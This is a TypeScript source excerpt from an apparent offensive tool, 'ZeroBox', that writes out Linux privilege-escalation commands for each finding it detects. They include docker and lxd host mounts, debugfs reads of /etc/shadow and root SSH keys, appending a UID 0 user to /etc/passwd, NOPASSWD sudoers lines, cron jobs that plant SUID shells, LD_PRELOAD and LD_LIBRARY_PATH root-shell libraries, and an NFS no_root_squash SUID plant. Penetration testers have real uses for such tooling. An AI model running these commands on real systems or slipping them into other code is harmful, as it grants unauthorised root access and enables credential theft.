    const url = binaryReferenceUrl(name, context);
    out.push(card(context, `Look up ${name} (${context})`, url,
      `ZeroBox has no built-in step for ${name} in this context yet. Open the reference page and use the exact path ${fullPath}.`,
      pathWhy, needsWarning));
  }
  return out;
}

/** Escalation steps for findings that are not tied to one binary. */
export function buildSpecialEscalation(kind: SpecialEscalationKind, extra: { filePath?: string; allowedCommand?: string; runAs?: string } = {}): EscalationCard[] {
  const allowed = extra.allowedCommand?.trim() || '<allowed command from sudo -l>';
  switch (kind) {
    case 'docker-group':
      return [card('shell', 'Mount the host filesystem from a container', 'docker images && docker run -v /:/mnt --rm -it alpine chroot /mnt sh',
        'docker group members control the daemon. Replace alpine with any image listed by `docker images`.', 'The container sees the host root at /mnt.', false)];
    case 'lxd-group':
      return [card('shell', 'Privileged LXD container with the host mounted',
        'lxc image list && lxc init <image> zb -c security.privileged=true && lxc config device add zb host disk source=/ path=/mnt/root recursive=true && lxc start zb && lxc exec zb /bin/sh',
        'Needs an image: import a small Alpine image you transfer to the box if `lxc image list` is empty. If it fails with "No storage pool", run `lxd init --auto` first. The host is at /mnt/root.', 'source=/ mounts the whole host filesystem.', false)];
    case 'disk-group':
      return [card('shell', 'Read the raw disk with debugfs', '/sbin/debugfs $(df --output=source / | tail -1)',
        'Opens the device that holds /. Inside debugfs, `cat /etc/shadow` or `cat /root/.ssh/id_rsa`. Works on ext2/3/4 only; on LVM the device is under /dev/mapper.', 'The disk group can read the block device directly.', false)];
    case 'writable-passwd':
      return [card('file-write', 'Add a UID 0 user to /etc/passwd',
        'echo "zb:$(openssl passwd -1 -salt zb zerobox):0:0:root:/root:/bin/bash" >> /etc/passwd && su zb',
        'Creates user `zb` with UID 0 and password `zerobox`.', 'Edit the live /etc/passwd, not a backup copy.', false)];
    case 'writable-shadow':
      return [card('file-write', 'Replace root\'s password hash', 'openssl passwd -6 zerobox',
        'Copy the hash into root\'s line in /etc/shadow (second field), save, then `su root` with password `zerobox`.', 'Back up the original line first.', false)];
    case 'writable-sudoers': {
      const file = quotePosixPath(extra.filePath || '/etc/sudoers').quoted;
      return [card('file-write', 'Grant yourself full sudo', `ls -l ${file} && echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> ${file} && sudo -i`,
        'Adds a full NOPASSWD rule for your user. sudo refuses to load a sudoers file that is world-writable or owned by a group other than root, and then stops working. So this only works when your write access comes from group root (gid 0). Otherwise use the writable file another way, or look for /etc/passwd or /etc/shadow.',
        'A syntax error in sudoers breaks sudo: append one clean line.', false)];
    }
    case 'writable-cron': {
      const path = extra.filePath ?? '';
      const file = path ? quotePosixPath(path).quoted : '<writable root script>';
      const isCrontab = path === '/etc/crontab' || path.startsWith('/etc/cron.d/');
      const line = isCrontab
        ? `echo '* * * * * root cp /bin/bash /tmp/zbbash; chmod +s /tmp/zbbash' >> ${file}`
        : `echo 'cp /bin/bash /tmp/zbbash; chmod +s /tmp/zbbash' >> ${file}`;
      return [card('file-write', 'Make root\'s job drop a SUID shell', line,
        isCrontab
          ? 'Adds a crontab entry that runs as root every minute. Wait a minute, then run `/tmp/zbbash -p`. Debian/Ubuntu cron skips crontab files that are group- or world-writable ("BAD FILE MODE" in syslog), so if nothing appears, that is why.'
          : 'Wait for the job to run (check the schedule), then run `/tmp/zbbash -p`. If the script ends with `exit`, put the line before it instead of appending.',
        'Append to the exact file the root job reads or executes.', false)];
    }
    case 'ld-preload':
      return [card('shell', 'Preload a library into an allowed sudo command',
        `printf '#include <stdlib.h>\\n#include <unistd.h>\\nvoid _init(){unsetenv("LD_PRELOAD");setgid(0);setuid(0);system("/bin/sh");}\\n' > /tmp/zb.c && gcc -fPIC -shared -nostartfiles -o /tmp/zb.so /tmp/zb.c && sudo LD_PRELOAD=/tmp/zb.so ${allowed}`,
        'env_keep keeps LD_PRELOAD, so the library runs as root before the allowed command. Needs gcc (or compile on your machine and transfer).', 'Use any command sudo -l allows.', false)];
    case 'ld-library-path':
      return [card('shell', 'Hijack a library of an allowed sudo command',
        `ldd ${allowed.split(' ')[0]} && printf '#include <stdlib.h>\\n#include <unistd.h>\\nstatic void h() __attribute__((constructor));\\nvoid h(){unsetenv("LD_LIBRARY_PATH");setgid(0);setuid(0);system("/bin/sh -p");}\\n' > /tmp/zb.c && gcc -fPIC -shared -o /tmp/<libname.so.N> /tmp/zb.c && sudo LD_LIBRARY_PATH=/tmp ${allowed}`,
        'Pick a library name from the ldd output, build the file under that name in /tmp, then run the allowed command. If it fails with "symbol lookup error", the program needs a symbol your library lacks: try another library from the ldd list.', 'Use any command sudo -l allows.', false)];
    case 'sudo-all': {
      const prefix = sudoPrefix(extra.runAs);
      const target = extra.allowedCommand?.trim();
      const shell = target && target !== 'ALL' && target.startsWith('/') ? target : '/bin/bash';
      if (prefix === 'sudo' && !(target && target.startsWith('/'))) {
        return [card('sudo', 'Become root', 'sudo -i', 'The rule allows every command, so open a root shell directly.', 'sudo -i starts a root login shell.', false)];
      }
      const note = isAllExceptRoot(extra.runAs)
        ? 'The rule excludes root, but sudo older than 1.8.28 runs `-u#-1` as root (check `sudo -V`).'
        : prefix === 'sudo' ? 'The rule allows this shell, so run it directly.' : 'The rule lets you run commands as this user, so open a shell as them.';
      return [card('sudo', 'Open a shell through the rule', `${prefix} ${shell}`, note, 'Use the exact command the rule allows.', false)];
    }
    case 'nfs-no-root-squash':
      return [
        card('file-write', 'On your machine (as root): plant a SUID shell on the share',
          'showmount -e <target> && mkdir -p /mnt/zb && mount -t nfs -o rw <target>:<export> /mnt/zb && cp /bin/bash /mnt/zb/zbbash && chmod +s /mnt/zb/zbbash',
          'Replace <target> and <export> with the values from showmount. Your own bash may not run on the target\'s libc: safer, copy the target\'s /bin/bash onto the share as your target user first, then on your machine run `chown root:root` and `chmod +s` on that copy.',
          'no_root_squash keeps your root UID on files you write to the share.', false),
        card('shell', 'On the target: run the planted shell', '<export path on target>/zbbash -p',
          '`-p` keeps the root effective UID from the SUID bit.', 'Use the export path as it appears on the target.', false),
      ];
    default:
      return [];
  }
}
